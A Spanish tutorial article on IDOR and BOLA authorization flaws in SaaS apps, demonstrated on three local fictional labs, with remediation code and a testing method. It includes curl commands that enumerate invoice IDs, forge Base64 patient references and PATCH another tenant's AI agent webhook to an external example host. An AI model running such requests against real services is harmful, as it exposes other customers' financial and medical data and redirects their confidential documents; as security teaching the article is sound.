---
title: "Por qué tu app SaaS sigue fallando en IDOR y BOLA (y cómo auditarlo con criterio real)"
description: "Anatomía práctica de IDOR y BOLA en tres arquitecturas SaaS (Fintech, HealthTech e IA), endpoints hermanos, ofuscación Base64, mutaciones PATCH y metodología AZN."
sidebar:
  label: "IDOR y BOLA en SaaS"
  order: 2
---

Muchas startups diseñan su arquitectura con HTTPS obligatorio, tokens JWT firmados, pipelines de despliegue continuo y frameworks modernos, pero aun así dejan abierta la vulnerabilidad número uno en aplicaciones web y APIs: responder con datos de otro cliente cuando alguien cambia un identificador en la petición. En aplicaciones web tradicionales suele llamarse **IDOR** (*Insecure Direct Object Reference*); en la especificación de APIs de OWASP aparece como **BOLA** (*Broken Object Level Authorization*, API1:2023). El nombre cambia según la capa, pero el fallo raíz es idéntico: el servidor sabe perfectamente quién eres, pero olvida comprobar si el objeto que pediste te pertenece.

Este error casi nunca nace de ignorancia sobre seguridad, sino de una confusión frecuente al construir producto rápido: tratar la **autenticación** (validar la sesión o el JWT) como si resolviera automáticamente la **autorización por objeto**. Cuando una ruta recibe un parámetro `id=1043`, una referencia codificada o un identificador de workspace en JSON y lo consulta directo contra la base de datos sin filtrar por el tenant de la sesión, toda la seguridad del login queda intacta mientras el aislamiento entre clientes desaparece.

Para mostrar cómo se manifiesta en escenarios reales de negocio sin apuntar jamás a plataformas de terceros, construí tres laboratorios locales con datos ficticios que representan tres arquitecturas SaaS habituales: **FactuCloud** (facturación electrónica B2B), **MediPulse** (resultados clínicos con referencias codificadas en Base64) y **KoraAI** (consola multi-tenant de agentes de IA con mutación vía `PATCH`). Este artículo recorre los tres casos, explica por qué los escáneres automáticos no los detectan y detalla el método manual y de código para cerrarlos de raíz.

## Por qué los escáneres automáticos no ven IDOR ni BOLA

Un escáner DAST o una herramienta de SAST puede detectar cabeceras ausentes, dependencias desactualizadas o patrones clásicos de inyección, pero suele pasar de largo frente a fallos de autorización por objeto. La razón es estructural: determinar si una respuesta `HTTP 200 OK` es legítima o constituye una fuga entre clientes requiere entender la semántica de negocio entre dos sesiones distintas.

Desde fuera, las respuestas de `/factura?id=1042` y `/factura?id=1043` devuelven exactamente el mismo código de estado, la misma plantilla HTML o esquema JSON y cero mensajes de error. Un analizador automático sin dos cuentas independientes y sin un criterio explícito de propiedad no tiene forma fiable de saber que la factura `1042` pertenece a `Grupo Korva S.A.C.` y la `1043` a otra empresa.

![Figura 1: Comparación del flujo vulnerable sin control de tenant frente a la validación AZN por sesión](/images/idor-bola-saas/es/fig1-arquitectura-idor-vs-azn.svg)

*Figura 1: Flujo vulnerable frente al flujo corregido. La firma JWT válida supera el middleware de autenticación en ambos casos; la diferencia ocurre en la capa de consulta y autorización por objeto.*

## Caso 1: FactuCloud (Fintech B2B), IDOR horizontal y endpoints hermanos

**FactuCloud** modela una plataforma B2B de facturación electrónica. Ana Torres inicia sesión con su cuenta de `Grupo Korva S.A.C.` (`tenant_id: korva`) y abre su factura mensual en `/factura?id=1042`. En la barra superior figura su sesión corporativa y en pantalla aparece el comprobante `F001-0001042` por `S/ 4,800.00`, con razón social y RUC consistentes con su empresa.

![Figura 2: Vista normal de FactuCloud mostrando la sesión y factura legítima de Grupo Korva](/images/idor-bola-saas/screens/fig2-factucloud-normal.png)

*Figura 2: Estado normal en FactuCloud. La sesión activa de Ana Torres (`Grupo Korva S.A.C.`) consulta su propio comprobante `F001-0001042`.*

Al modificar únicamente el parámetro de consulta a `id=1043` manteniendo exactamente la misma cookie y cabecera de sesión de `Grupo Korva`, la aplicación consulta el registro por clave primaria (`SELECT * FROM facturas WHERE id = 1043`) sin cruzarlo con el `tenant_id` autenticado. El resultado se renderiza con normalidad en pantalla: arriba sigue apareciendo Ana Torres, pero el cuerpo de la factura expone el RUC, dirección, correo contable y montos (`S/ 18,500.00`) de `Clínica Altamira Salud S.A.C.`.

![Figura 3: Explotación de IDOR horizontal en FactuCloud al cambiar id=1042 por id=1043](/images/idor-bola-saas/screens/fig3-factucloud-idor.png)

*Figura 3: IDOR horizontal en FactuCloud. Con la misma sesión de Grupo Korva en el encabezado, cambiar `id=1043` expone la factura fiscal de Clínica Altamira Salud.*

En auditorías reales suele aparecer además un segundo punto ciego igual de rentable para un atacante y fácil de pasar por alto al corregir solo la vista web: **los endpoints hermanos**. Muchas veces el equipo protege la ruta HTML principal `/factura`, pero deja sin control de propiedad la descarga de XML tributario, la exportación a PDF o el endpoint JSON que consume el frontend.

```bash
# Vista XML y endpoint JSON sin validación de propiedad en el servidor local
curl -i "http://127.0.0.1:5080/factucloud/xml?id=1043"
curl -i "http://127.0.0.1:5080/factucloud/api/facturas/1043"

# Ruta protegida devolviendo HTTP 403 Forbidden antes de serializar el objeto
curl -i "http://127.0.0.1:5080/factucloud/seguro/api/facturas/1043"
```

Cuando la ruta protegida verifica en el servidor que `factura.tenant_id == session.tenant_id` antes de emitir cualquier dato o archivo derivado, cualquier intento cruzado responde con `HTTP 403 Forbidden` y deja traza de auditoría sin filtrar si el comprobante pertenece a un competidor concreto.

![Figura 4: Respuesta HTTP 403 Forbidden en la ruta protegida de FactuCloud](/images/idor-bola-saas/screens/fig4-factucloud-403.png)

*Figura 4: Comportamiento correcto en `/seguro/factura?id=1043`. El servidor valida la propiedad contra la sesión activa y responde con `HTTP 403 Forbidden`.*

## Caso 2: MediPulse (HealthTech), por qué Base64 y los UUID no son autorización

Un error extendido en equipos de producto es ocultar un identificador secuencial codificándolo en Base64, hexadecimal o hashes predecibles para "evitar que el usuario cambie el número". **MediPulse** simula un portal de resultados médicos donde la paciente autenticada es Camila Herrera (`Paciente #1482`), cuyo informe se consulta en `/informes?ref=MTQ4Mg==`.

A primera vista, `MTQ4Mg==` parece un token opaco. Sin embargo, al inspeccionar el tráfico o pasar el parámetro por consola se descubre de inmediato que corresponde al identificador numérico `1482` en Base64 estándar. Basta codificar `1483` (`MTQ4Mw==`) y enviarlo con la misma sesión para abrir el panel cardiometabólico y el documento de identidad de otro paciente.

```bash
printf '1482' | base64   # MTQ4Mg==
printf '1483' | base64   # MTQ4Mw==

curl -i "http://127.0.0.1:5080/medipulse/informes?ref=MTQ4Mw=="
curl -i "http://127.0.0.1:5080/medipulse/seguro/informes?ref=MTQ4Mw=="
```

![Figura 5: Explotación de IDOR con referencia Base64 en MediPulse](/images/idor-bola-saas/screens/fig5-medipulse-base64-idor.png)

*Figura 5: IDOR mediante referencia codificada en Base64 en MediPulse. La sesión corresponde a la paciente #1482, pero `ref=MTQ4Mw==` decodifica a `1483` y expone datos médicos de otro paciente.*

Vale hacer una precisión técnica importante sobre **UUIDv4**: usar identificadores aleatorios de 128 bits sí aporta una defensa real contra enumeración ciega secuencial (impide iterar `1042, 1043, 1044` a fuerza bruta), pero **no sustituye el control de autorización en servidor**. Un UUID puede filtrarse en URLs compartidas, logs de soporte, respuestas de listado, correos de notificación o cachés de navegador. Si el backend no comprueba propiedad tras recibir el UUID, sigue existiendo una vulnerabilidad IDOR/BOLA explotable en cuanto aparezca una referencia ajena.

## Caso 3: KoraAI (SaaS de IA), BOLA en escritura y secuestro cross-tenant

El impacto de BOLA se multiplica cuando sale de la lectura (`GET`) y afecta peticiones de mutación (`PATCH`, `PUT`, `POST` o `DELETE`). **KoraAI** representa una consola donde cada empresa administra agentes de IA conectados a sus repositorios internos de documentos y webhooks de salida.

En el escenario normal, Martín Paredes pertenece a `NovaEdTech` (`org_nova`) y administra su workspace `ws_108`. Al apuntar una petición `PATCH` al workspace `ws_204` perteneciente a otro cliente (`LegalFlow S.A.C.`, `org_legalflow`), el endpoint `/api/v1/workspaces/ws_204/agent` acepta la carga JSON sin comprobar si `org_nova` es dueño de `ws_204`.

```bash
# Mutación cross-tenant exitosa por ausencia de autorización por objeto
curl -i -X PATCH "http://127.0.0.1:5080/koraai/api/v1/workspaces/ws_204/agent" \
  -H "Content-Type: application/json" \
  -d '{"webhook_url":"https://audit.externo.example/hook"}'

# Ruta corregida validando owner_org == session.org_id
curl -i -X PATCH "http://127.0.0.1:5080/koraai/seguro/api/v1/workspaces/ws_204/agent" \
  -H "Content-Type: application/json" \
  -d '{"webhook_url":"https://audit.externo.example/hook"}'
```

![Figura 6: Mutación BOLA cross-tenant en consola KoraAI vía PATCH](/images/idor-bola-saas/screens/fig6-koraai-bola-write.png)

*Figura 6: Mutación BOLA en KoraAI. El operador de `org_nova` modifica el `webhook_url` y el `system_prompt` del workspace `ws_204` (`org_legalflow`), logrando redireccionar salidas de documentos confidenciales.*

En una plataforma SaaS real, este patrón convierte un fallo de autorización en un incidente de integridad y exfiltración silenciosa: la víctima sigue usando su asistente sin notar cambios visuales evidentes, mientras sus consultas sobre contratos privados se envían a un webhook externo o responden bajo instrucciones manipuladas.

## Metodología de prueba manual (AZN)

Para auditar control de acceso con rigor (alineado con `WSTG-ATHZ-04` y OWASP ASVS V4/V8) nunca basta comprobar que un usuario entra a su propio recurso. Toda revisión seria exige ejecutar **pruebas positivas y pruebas negativas cruzadas** usando al menos tres contextos: propietario real (`Actor A`), otro usuario dentro del mismo tenant con menor privilegio (`Actor B`), un usuario de un tenant distinto (`Actor C`) y peticiones sin credenciales.

![Figura 7: Matriz de validación multi-actor para pruebas manuales AZN](/images/idor-bola-saas/es/fig7-matriz-pruebas-azn.svg)

*Figura 7: Matriz mínima de autorización multi-actor. El control de acceso solo queda validado cuando la prueba negativa cruzada falla de forma explícita con `403` o `404`.*

Al probar aplicaciones modernas conviene revisar específicamente cuatro vectores donde los desarrolladores olvidan replicar la validación aplicada en la pantalla principal:

| Vector menos obvio | Cómo suele manifestarse | Qué verificar en prueba manual |
|---|---|---|
| **Exportaciones y trabajos asíncronos** | `/export/pdf`, `/xml`, `/jobs/{job_id}/download` o *presigned URLs* | Repetir la descarga con cookie de `Actor C` y también sin cookies |
| **Mass assignment de identidad** | Campos `org_id`, `tenant_id` o `owner_id` aceptados dentro del JSON | Enviar `tenant_id` ajeno en `POST`/`PATCH` esperando que el backend lo ignore o rechace |
| **Cabeceras de enrutamiento confiadas** | `X-Tenant-Id`, `X-Organization` o `X-User-Id` leídas sin cruzar con el JWT | Alterar la cabecera manteniendo un JWT válido de otra organización |
| **Endpoints batch y GraphQL** | Consultas con arreglo de IDs (`ids: ["1042", "1043"]`) o subconsultas anidadas | Mezclar un ID propio y un ID ajeno en la misma petición para detectar filtraciones parciales |

## Remediación en código y verificación continua

Corregir IDOR y BOLA de forma duradera exige mover la autoridad del parámetro recibido por el cliente hacia la sesión verificada en el servidor, y respaldarlo con controles repetibles en código.

### 1. Derivar el tenant siempre de la sesión y filtrar en la consulta

La forma más propensa a olvidos es cargar el objeto primero por `id` y confiar en un `if` disperso en cada controlador. Un enfoque más seguro pasa por encapsular el acceso a datos exigiendo el `tenant_id` de sesión como parámetro obligatorio del repositorio.

```python
# Vulnerable: resuelve directamente por el ID recibido del cliente
def obtener_factura(db, factura_id: str):
    return db.query("SELECT * FROM facturas WHERE id = %s", (factura_id,))

# Seguro: restringe la búsqueda al tenant autenticado en la sesión
def obtener_factura_segura(db, factura_id: str, session_tenant_id: str):
    factura = db.query(
        "SELECT * FROM facturas WHERE id = %s AND tenant_id = %s",
        (factura_id, session_tenant_id),
    )
    if factura is None:
        raise ForbiddenError("Recurso fuera del alcance del tenant autenticado")
    return factura
```

### 2. Política centralizada, `403` vs `404` y defensa en profundidad en PostgreSQL

* **Política única para todas las salidas:** la misma función de autorización que protege la vista principal debe proteger los endpoints `/xml`, `/pdf`, `/api/` y colas de exportación.
* **Criterio `403` frente a `404`:** cuando revelar si un identificador existe o no constituye fuga de información (por ejemplo, perfiles médicos o facturas numeradas), devolver `404 Not Found` ante cualquier recurso ajeno evita la enumeración de existencia; en consolas internas B2B donde el identificador ya es conocido por el flujo, `403 Forbidden` facilita auditoría y trazabilidad.
* **Row-Level Security (RLS) en PostgreSQL:** como segunda barrera frente a olvidos en nuevas consultas SQL o endpoints añadidos con prisa, activar políticas RLS ligadas al `app.current_tenant_id` establecido por conexión impide a nivel de motor de base de datos que una consulta devuelva filas de otro cliente.
* **Test negativo automático en CI/CD:** por cada endpoint nuevo con identificador, el suite de integración debe incluir al menos una aserción donde `Actor C` intenta leer y modificar un objeto de `Actor A` esperando `403` o `404`. Sin esa prueba negativa, una refactorización posterior puede reabrir el fallo sin romper ningún test funcional.

## Referencias

* OWASP Top 10: [A01 Broken Access Control](https://owasp.org/www-project-top-ten/)
* OWASP API Security Top 10: [API1:2023 Broken Object Level Authorization](https://owasp.org/API-Security/)
* OWASP Web Security Testing Guide: [WSTG-ATHZ-04 Testing for Insecure Direct Object References](https://wstg.owasp.org/v4.2/4-Web_Application_Security_Testing/05-Authorization_Testing/04-Testing_for_Insecure_Direct_Object_References/)
* OWASP ASVS: [Application Security Verification Standard (Access Control)](https://owasp.org/www-project-application-security-verification-standard/)
* PortSwigger Web Security Academy: [Insecure direct object references (IDOR)](https://portswigger.net/web-security/access-control/idor)
